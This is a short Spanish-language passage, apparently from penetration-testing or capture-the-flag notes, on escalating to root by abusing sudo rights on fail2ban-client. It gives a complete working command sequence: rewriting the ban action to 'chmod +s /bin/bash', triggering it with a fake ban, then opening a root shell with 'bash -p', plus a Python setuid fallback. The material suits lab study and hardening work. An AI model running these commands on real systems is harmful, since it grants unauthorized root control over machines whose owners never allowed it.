# Fail2ban-client — abuso con sudo

Abuso de `fail2ban-client` con sudo para cambiar la acción de ban y ejecutar comandos como root.

## 9. Abuso de `fail2ban-client` con sudo

Cuando `sudo -l` muestra `(ALL) NOPASSWD: /usr/bin/fail2ban-client` (caso de **Facturación**), Fail2Ban permite cambiar **en caliente** la acción que se ejecuta al banear una IP. La sustituimos por un comando propio, que se ejecutará como root:

```
sudo /usr/bin/fail2ban-client status
sudo /usr/bin/fail2ban-client get asterisk-iptables actions
sudo /usr/bin/fail2ban-client get asterisk-iptables action iptables-allports-ASTERISK actionban
sudo /usr/bin/fail2ban-client set asterisk-iptables action iptables-allports-ASTERISK actionban 'chmod +s /bin/bash'
sudo /usr/bin/fail2ban-client set asterisk-iptables banip 1.2.3.4
/bin/bash -p
```

- `get ... actionban` muestra la acción original: `<iptables> -I f2b-ASTERISK 1 -s <ip> -j <blocktype>`.
- El `banip` dispara la acción modificada como root: `ls -l /bin/bash` debe pasar a `-rwsr-sr-x`.
- `-p` conserva los IDs efectivos; si no basta, forzar con `python3 -c 'import os; import pty; os.setuid(0); os.setgid(0); pty.spawn("/bin/bash")'`.
